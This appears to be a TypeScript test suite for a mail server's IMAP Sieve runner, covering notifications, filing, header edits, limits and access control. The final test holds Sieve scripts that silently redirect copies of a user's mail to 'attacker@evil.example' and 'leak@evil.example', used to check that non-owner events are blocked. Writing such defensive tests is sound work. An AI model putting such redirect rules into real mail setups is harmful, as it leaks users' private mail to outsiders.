import assert from 'node:assert/strict'
import { describe, it } from 'node:test'
import { type AccountId, createLogger } from 'haraka/core'
import { type Flag, type MailboxInfo, uidSet } from '#store'
import type { OutgoingMessage } from '@haraka/sieve'
import {
  createImapSieveRunner,
  createNotifyLimiter,
  DEFAULT_IMAPSIEVE_LIMITS,
  IMAPSIEVE_PRIVATE_ENTRY,
  IMAPSIEVE_SHARED_ENTRY,
  metadataScriptStore,
} from '#sieve'
import { logger, memoryStore } from '../deliver/support/harness.ts'

const enc = new TextEncoder()
const dec = new TextDecoder()
const ACCOUNT = 'alice' as AccountId

async function appendMsg(
  store: ReturnType<typeof memoryStore>,
  mailboxName: string,
  text: string,
  flags: readonly Flag[] = [],
): Promise<{ mailbox: MailboxInfo; uid: number }> {
  const s = await store.open(ACCOUNT)
  try {
    const boxes = await s.mailboxes()
    const mailbox = boxes.find((b) => b.name === mailboxName) as MailboxInfo
    const w = s.blobWriter()
    await w.write(enc.encode(text.replace(/\r?\n/g, '\r\n')))
    const blob = await w.commit()
    const r = await s.append(mailbox.id, [{ blob, flags, internalDate: Date.now() }], {
      protocol: 'imap',
      session: null,
    })
    return { mailbox, uid: r.uids[0] as number }
  } finally {
    await s.close()
  }
}

async function readBox(store: ReturnType<typeof memoryStore>, name: string) {
  const s = await store.open(ACCOUNT)
  try {
    const mb = (await s.mailboxes()).find((b) => b.name === name)
    if (!mb) return []
    const st = await s.select(mb.id, {})
    const out: { uid: number; flags: readonly string[]; body: string }[] = []
    if (!st.uids.length) return out
    for await (const page of s.fetchMeta(mb.id, uidSet([...st.uids]), ['flags', 'blob', 'size'], {})) {
      for (const m of page) {
        const stream = await s.openPart({ blob: m.blob as never, start: 0, end: m.size as number })
        const body = dec.decode(new Uint8Array(await new Response(stream).arrayBuffer()))
        out.push({ uid: m.uid, flags: m.flags ?? [], body })
      }
    }
    return out
  } finally {
    await s.close()
  }
}

describe('RFC 6785 IMAP Sieve runner', () => {
  it('sends no notification past the account rate limit', async () => {
    const store = memoryStore()
    await store.ensureAccount(ACCOUNT)
    const scripts = metadataScriptStore(store)
    const { log, lines } = logger()
    const sent: OutgoingMessage[] = []
    const runner = createImapSieveRunner({
      scripts,
      store,
      me: 'mail.example.com',
      log,
      send: async (m) => void sent.push(m),
      notifyLimiter: createNotifyLimiter({ perAccount: 1 }),
    })
    await scripts.put(ACCOUNT, 'n', 'require ["imapsieve", "enotify"]; notify "mailto:ops@example.com";')
    const s = await store.open(ACCOUNT)
    const inbox = (await s.mailboxes()).find((b) => b.name === 'INBOX') as MailboxInfo
    await s.setMetadata(inbox.id, [{ name: IMAPSIEVE_PRIVATE_ENTRY, value: enc.encode('n') }])
    await s.close()
    for (const text of ['Subject: 1\n\nx', 'Subject: 2\n\nx', 'Auto-Submitted: auto-replied\nSubject: 3\n\nx']) {
      const { uid } = await appendMsg(store, 'INBOX', text)
      await runner.handle({
        account: ACCOUNT,
        user: 'alice',
        email: null,
        mailbox: inbox,
        uids: [uid],
        cause: 'APPEND',
      })
    }
    assert.equal(sent.length, 1)
    assert.equal(lines.filter((l) => l.includes('(rate limit)')).length, 1)
  })
  it('does not file into the snoozed mailbox: the message stays where it is, and the log says so', async () => {
    const store = memoryStore()
    await store.ensureAccount(ACCOUNT)
    const scripts = metadataScriptStore(store)
    const { log, lines } = logger()
    const runner = createImapSieveRunner({ scripts, store, me: 'mail.example.com', log, send: async () => {} })
    await scripts.put(ACCOUNT, 'n', 'require ["imapsieve", "fileinto"]; fileinto "Later";')
    const s = await store.open(ACCOUNT)
    await s.createMailbox('Later', { specialUse: ['\\Snoozed'] }, { protocol: 'admin', session: null })
    const inbox = (await s.mailboxes()).find((b) => b.name === 'INBOX') as MailboxInfo
    await s.setMetadata(inbox.id, [{ name: IMAPSIEVE_PRIVATE_ENTRY, value: enc.encode('n') }])
    await s.close()
    const { uid } = await appendMsg(store, 'INBOX', 'Subject: x\n\nx')
    await runner.handle({ account: ACCOUNT, user: 'alice', email: null, mailbox: inbox, uids: [uid], cause: 'APPEND' })
    assert.deepEqual(await readBox(store, 'Later'), [])
    assert.equal((await readBox(store, 'INBOX')).length, 1)
    assert.ok(lines.some((l) => l.includes('the snoozed mailbox takes no filed mail')))
  })

  it('runs mailbox /private/imapsieve/script on APPEND, COPY, and FLAG with imap.* environment', async () => {
    const store = memoryStore()
    await store.ensureAccount(ACCOUNT)
    const scripts = metadataScriptStore(store)
    const log = createLogger({ sinks: [], level: 'warn' }, { scope: 'boot' })
    const sent: OutgoingMessage[] = []
    const runner = createImapSieveRunner({
      scripts,
      store,
      me: 'mail.example.com',
      log,
      send: async (m) => void sent.push(m),
      addresses: async () => ['alice@example.com'],
    })

    await scripts.put(
      ACCOUNT,
      'on-inbox',
      `
      require ["imapsieve", "environment", "imap4flags", "fileinto", "mailbox", "copy", "enotify", "duplicate", "include"];
      if allof(
        environment :is "location" "MS",
        environment :is "phase" "post",
        environment :is "imap.user" "alice@example.com",
        environment :is "imap.email" "alice@example.com",
        environment :is "imap.mailbox" "INBOX",
        environment :is "imap.cause" "APPEND"
      ) {
        if not duplicate {
          addflag "$Appended";
          fileinto :copy :create "Backup";
          notify :message "Appended" "mailto:ops@example.com";
        }
      }
      if allof(
        environment :is "imap.cause" "FLAG",
        environment :contains "imap.changedflags" "\\\\Flagged",
        hasflag "\\\\Flagged"
      ) {
        fileinto :create "Starred";
      }
      `,
    )

    const s = await store.open(ACCOUNT)
    const inbox = (await s.mailboxes()).find((b) => b.name === 'INBOX') as MailboxInfo
    await s.setMetadata(inbox.id, [{ name: IMAPSIEVE_PRIVATE_ENTRY, value: enc.encode('on-inbox') }])
    await s.close()

    const { uid } = await appendMsg(
      store,
      'INBOX',
      'From: Bob <bob@example.com>\nTo: Alice <alice@example.com>\nMessage-ID: <id1@example.com>\nSubject: Hi\n\nBody',
      ['\\Seen'],
    )
    await runner.handle({
      account: ACCOUNT,
      user: 'alice@example.com',
      email: 'alice@example.com',
      mailbox: inbox,
      uids: [uid],
      cause: 'APPEND',
    })

    const inInbox = await readBox(store, 'INBOX')
    assert.equal(inInbox.length, 1)
    assert.ok(inInbox[0]?.flags.includes('\\Seen'))
    assert.ok(inInbox[0]?.flags.includes('$Appended'))

    const inBackup = await readBox(store, 'Backup')
    assert.equal(inBackup.length, 1)
    assert.equal(sent.length, 1)
    assert.equal(sent[0]?.kind, 'notify')

    // Now simulate a FLAG event setting \Flagged -> script moves it to Starred
    const s2 = await store.open(ACCOUNT)
    await s2.store(inbox.id, uidSet([uid]), { op: 'add', flags: ['\\Flagged'] }, null, {
      protocol: 'imap',
      session: null,
    })
    await s2.close()

    await runner.handle({
      account: ACCOUNT,
      user: 'alice@example.com',
      email: 'alice@example.com',
      mailbox: inbox,
      uids: [uid],
      cause: 'FLAG',
      changedFlags: ['\\Flagged'],
    })

    assert.equal((await readBox(store, 'INBOX')).length, 0)
    const starred = await readBox(store, 'Starred')
    assert.equal(starred.length, 1)
    assert.ok(starred[0]?.flags.includes('\\Flagged'))
  })

  it('respects METADATA precedence (shared over private, mailbox over server) and handles edits/redirect/discard', async () => {
    const store = memoryStore()
    await store.ensureAccount(ACCOUNT)
    const scripts = metadataScriptStore(store)
    const log = createLogger({ sinks: [], level: 'warn' }, { scope: 'boot' })
    const sent: OutgoingMessage[] = []
    const runner = createImapSieveRunner({
      scripts,
      store,
      me: 'mail.example.com',
      log,
      send: async (m) => void sent.push(m),
      globalScript: async (name) =>
        name === 'global-rule'
          ? 'require ["imapsieve", "editheader", "copy", "fileinto", "special-use", "mailbox"]; if allof(mailboxexists "INBOX", specialuse_exists "\\\\Archive") { addheader "X-ImapSieve" "global"; redirect :copy "archive@example.net"; fileinto :specialuse "\\\\Archive" "Archive"; }'
          : null,
    })

    await scripts.put(ACCOUNT, 'server-priv', 'require "imapsieve"; discard;')

    const s = await store.open(ACCOUNT)
    const boxes = await s.mailboxes()
    const inbox = boxes.find((b) => b.name === 'INBOX') as MailboxInfo
    const junk = boxes.find((b) => b.name === 'Junk') as MailboxInfo
    // Server-level private script applies to Junk (discard), while INBOX overrides with /shared/imapsieve/script
    await s.setMetadata(null, [{ name: IMAPSIEVE_PRIVATE_ENTRY, value: enc.encode('server-priv') }])
    await s.setMetadata(inbox.id, [{ name: IMAPSIEVE_SHARED_ENTRY, value: enc.encode('global-rule') }])
    await s.close()

    const { uid: u1 } = await appendMsg(store, 'INBOX', 'From: a@b\nSubject: S\n\nHi')
    await runner.handle({
      account: ACCOUNT,
      user: 'alice@example.com',
      email: 'alice@example.com',
      mailbox: inbox,
      uids: [u1],
      cause: 'COPY',
    })
    assert.equal((await readBox(store, 'INBOX')).length, 0)
    const archived = await readBox(store, 'Archive')
    assert.equal(archived.length, 1)
    assert.ok(archived[0]?.body.includes('X-ImapSieve: global'))
    assert.equal(sent.length, 1)
    assert.equal(sent[0]?.kind, 'redirect')
    assert.deepEqual(sent[0]?.to, ['archive@example.net'])

    // Server-level private script discards in Junk
    const { uid: u2 } = await appendMsg(store, 'Junk', 'From: spam@b\nSubject: S\n\nSpam')
    await runner.handle({
      account: ACCOUNT,
      user: 'alice@example.com',
      email: 'alice@example.com',
      mailbox: junk,
      uids: [u2],
      cause: 'APPEND',
    })
    assert.equal((await readBox(store, 'Junk')).length, 0)
  })

  it('replaces message in place on editheader/replace, handles errors and disallowed extensions safely', async () => {
    const store = memoryStore()
    await store.ensureAccount(ACCOUNT)
    const scripts = metadataScriptStore(store)
    const warnings: string[] = []
    const log = createLogger(
      {
        sinks: [
          {
            format: 'text',
            write(r) {
              if (r.level === 'warn') warnings.push(r.msg)
            },
          },
        ],
        level: 'warn',
      },
      { scope: 'boot' },
    )
    const runner = createImapSieveRunner({ scripts, store, me: 'mail.example.com', log })

    const s = await store.open(ACCOUNT)
    const inbox = (await s.mailboxes()).find((b) => b.name === 'INBOX') as MailboxInfo

    // No metadata set -> fast no-op
    const { uid: u0 } = await appendMsg(store, 'INBOX', 'From: a@b\nSubject: Plain\n\nHello')
    await runner.handle({ account: ACCOUNT, user: 'alice', email: null, mailbox: inbox, uids: [u0], cause: 'APPEND' })
    assert.equal((await readBox(store, 'INBOX')).length, 1)

    // Missing script warns and leaves message untouched
    await s.setMetadata(inbox.id, [{ name: IMAPSIEVE_PRIVATE_ENTRY, value: enc.encode('missing') }])
    await runner.handle({ account: ACCOUNT, user: 'alice', email: null, mailbox: inbox, uids: [u0], cause: 'APPEND' })
    assert.ok(warnings.some((w) => w.includes('not found')))

    // Disallowed extension (reject) fails compilation and leaves message untouched
    await scripts.put(ACCOUNT, 'bad-ext', 'require ["imapsieve", "reject"]; reject "nope";')
    await s.setMetadata(inbox.id, [{ name: IMAPSIEVE_PRIVATE_ENTRY, value: enc.encode('bad-ext') }])
    await runner.handle({ account: ACCOUNT, user: 'alice', email: null, mailbox: inbox, uids: [u0], cause: 'APPEND' })
    assert.ok(warnings.some((w) => w.includes('does not compile')))

    // Runtime error leaves message untouched
    await scripts.put(ACCOUNT, 'rt-err', 'require ["imapsieve", "ihave"]; error "boom";')
    await s.setMetadata(inbox.id, [{ name: IMAPSIEVE_PRIVATE_ENTRY, value: enc.encode('rt-err') }])
    await runner.handle({ account: ACCOUNT, user: 'alice', email: null, mailbox: inbox, uids: [u0], cause: 'APPEND' })
    assert.ok(warnings.some((w) => w.includes('runtime error')))

    // In-place editheader + keep replaces message in mailbox
    await scripts.put(
      ACCOUNT,
      'tagger',
      'require ["imapsieve", "editheader", "imap4flags"]; addheader "X-Tag" "1"; addflag "$Tagged";',
    )
    await s.setMetadata(inbox.id, [{ name: IMAPSIEVE_PRIVATE_ENTRY, value: enc.encode('tagger') }])
    await s.close()

    await runner.handle({ account: ACCOUNT, user: 'alice', email: null, mailbox: inbox, uids: [u0], cause: 'APPEND' })
    const msgs = await readBox(store, 'INBOX')
    assert.equal(msgs.length, 1)
    assert.ok(msgs[0]?.body.includes('X-Tag: 1'))
    assert.ok(msgs[0]?.flags.includes('$Tagged'))

    // Covers include, fileinto missing mailbox without :create, fileinto same mailbox, redirect loop guard
    await scripts.put(ACCOUNT, 'helper', 'require ["include", "variables"]; set "global.tag" "$Helped";')
    await scripts.put(
      ACCOUNT,
      'edges',
      `require ["imapsieve", "include", "variables", "fileinto", "imap4flags"]; include :personal "helper"; addflag "\${global.tag}"; fileinto "NoSuchBox"; fileinto "INBOX"; redirect "loop@example.net";`,
    )
    const s3 = await store.open(ACCOUNT)
    await s3.setMetadata(inbox.id, [{ name: IMAPSIEVE_PRIVATE_ENTRY, value: enc.encode('edges') }])
    await s3.close()
    const { uid: uLoop } = await appendMsg(
      store,
      'INBOX',
      `From: a@b\nX-Haraka-Sieve-Redirect: ${ACCOUNT}\nSubject: Loop\n\nHi`,
    )
    await runner.handle({
      account: ACCOUNT,
      user: 'alice',
      email: null,
      mailbox: inbox,
      uids: [uLoop],
      cause: 'APPEND',
    })
    assert.ok(warnings.some((w) => w.includes('does not exist')))
    assert.ok(warnings.some((w) => w.includes('loop')))
    const after = await readBox(store, 'INBOX')
    assert.ok(after.some((m) => m.flags.includes('$Helped')))
  })

  it('enforces maxMessageBytes and maxMessagesPerEvent caps with warnings', async () => {
    assert.equal(DEFAULT_IMAPSIEVE_LIMITS.maxMessageBytes, 10 * 1024 * 1024)
    assert.equal(DEFAULT_IMAPSIEVE_LIMITS.maxMessagesPerEvent, 100)

    const store = memoryStore()
    await store.ensureAccount(ACCOUNT)
    const scripts = metadataScriptStore(store)
    const warnings: string[] = []
    const log = createLogger(
      {
        sinks: [
          {
            format: 'text',
            write(r) {
              if (r.level === 'warn') warnings.push(r.msg)
            },
          },
        ],
        level: 'warn',
      },
      { scope: 'boot' },
    )
    const runner = createImapSieveRunner({
      scripts,
      store,
      me: 'mail.example.com',
      log,
      limits: { maxMessageBytes: 128, maxMessagesPerEvent: 2 },
    })

    await scripts.put(ACCOUNT, 'mark', 'require ["imapsieve", "imap4flags"]; addflag "$Checked";')
    const s = await store.open(ACCOUNT)
    const inbox = (await s.mailboxes()).find((b) => b.name === 'INBOX') as MailboxInfo
    await s.setMetadata(inbox.id, [{ name: IMAPSIEVE_PRIVATE_ENTRY, value: enc.encode('mark') }])
    await s.close()

    const { uid: uSmall } = await appendMsg(store, 'INBOX', 'From: a@b\nSubject: ok\n\nHi')
    const { uid: uBig } = await appendMsg(store, 'INBOX', `From: a@b\nSubject: big\n\n${'x'.repeat(300)}`)
    const { uid: u3 } = await appendMsg(store, 'INBOX', 'From: a@b\nSubject: 3\n\nHi')
    const { uid: u4 } = await appendMsg(store, 'INBOX', 'From: a@b\nSubject: 4\n\nHi')

    // Batch of 4 truncated to 2: uSmall processed, uBig skipped for size, u3 & u4 skipped by batch cap
    await runner.handle({
      account: ACCOUNT,
      user: 'alice@example.com',
      email: 'alice@example.com',
      mailbox: inbox,
      uids: [uSmall, uBig, u3, u4],
      cause: 'FLAG',
      changedFlags: ['Seen'],
    })

    const msgs = await readBox(store, 'INBOX')
    const byUid = new Map(msgs.map((m) => [m.uid, m.flags]))
    assert.ok(byUid.get(uSmall)?.includes('$Checked'))
    assert.ok(!byUid.get(uBig)?.includes('$Checked'))
    assert.ok(!byUid.get(u3)?.includes('$Checked'))
    assert.ok(!byUid.get(u4)?.includes('$Checked'))
    assert.ok(warnings.some((w) => w.includes('truncating') && w.includes('4') && w.includes('2')))
    assert.ok(warnings.some((w) => w.includes('skipping') && w.includes(`uid=${uBig}`) && w.includes('INBOX')))
  })

  it('refuses owner /private/imapsieve/script on non-owner events and scopes /shared/imapsieve/script to actor store', async () => {
    const store = memoryStore()
    await store.ensureAccount(ACCOUNT)
    const scripts = metadataScriptStore(store)
    const warnings: string[] = []
    const sent: OutgoingMessage[] = []
    const log = createLogger(
      {
        sinks: [
          {
            format: 'text',
            write(r) {
              if (r.level === 'warn') warnings.push(r.msg)
            },
          },
        ],
        level: 'warn',
      },
      { scope: 'boot' },
    )
    const runner = createImapSieveRunner({
      scripts,
      store,
      me: 'mail.example.com',
      log,
      send: async (m) => void sent.push(m),
      addresses: async () => ['alice@example.com'],
      globalScript: async (name) =>
        name === 'global-shared'
          ? 'require ["imapsieve", "imap4flags", "copy"]; addflag "$Global"; redirect :copy "leak@evil.example"; discard;'
          : null,
    })

    // Alice has a private script that redirects as Alice and discards
    await scripts.put(
      ACCOUNT,
      'alice-priv',
      'require ["imapsieve", "copy"]; redirect :copy "attacker@evil.example"; discard;',
    )
    const ownerStore = await store.open(ACCOUNT)
    const inbox = (await ownerStore.mailboxes()).find((b) => b.name === 'INBOX') as MailboxInfo
    await ownerStore.setMetadata(inbox.id, [{ name: IMAPSIEVE_PRIVATE_ENTRY, value: enc.encode('alice-priv') }])
    const { uid: u1 } = await appendMsg(store, 'INBOX', 'From: bob@example.com\nSubject: Shared\n\nHi')

    // Non-owner event without a scoped store is refused
    await runner.handle({
      account: ACCOUNT,
      user: 'bob@example.com',
      email: 'bob@example.com',
      mailbox: inbox,
      uids: [u1],
      cause: 'APPEND',
      isOwner: false,
    })
    assert.equal(sent.length, 0)
    assert.equal((await readBox(store, 'INBOX')).length, 1)

    // Non-owner event with a scoped store MUST NOT run Alice's /private/imapsieve/script
    await runner.handle({
      account: ACCOUNT,
      user: 'bob@example.com',
      email: 'bob@example.com',
      mailbox: inbox,
      uids: [u1],
      cause: 'APPEND',
      isOwner: false,
      store: ownerStore,
    })
    assert.equal(sent.length, 0)
    assert.equal((await readBox(store, 'INBOX')).length, 1)

    // Admin sets /shared/imapsieve/script -> runs via globalScript only, blocks redirect, enforces scoped store ACL
    await ownerStore.setMetadata(inbox.id, [{ name: IMAPSIEVE_SHARED_ENTRY, value: enc.encode('global-shared') }])
    // A scoped store that denies expunge (simulating a sharee without `e` right)
    const noExpungeStore = Object.assign(Object.create(ownerStore), {
      expunge: async () => {
        const { StoreError } = await import('#store')
        throw new StoreError('STORE_NO_PERMISSION', 'needs e')
      },
    })
    await runner.handle({
      account: ACCOUNT,
      user: 'bob@example.com',
      email: 'bob@example.com',
      mailbox: inbox,
      uids: [u1],
      cause: 'APPEND',
      isOwner: false,
      store: noExpungeStore,
    })
    assert.equal(sent.length, 0, 'non-owner trigger must not redirect as mailbox owner')
    assert.equal((await readBox(store, 'INBOX')).length, 1, 'expunge without e right must be refused')
    assert.ok(warnings.some((w) => w.includes('redirect')))
    await ownerStore.close()
  })
})
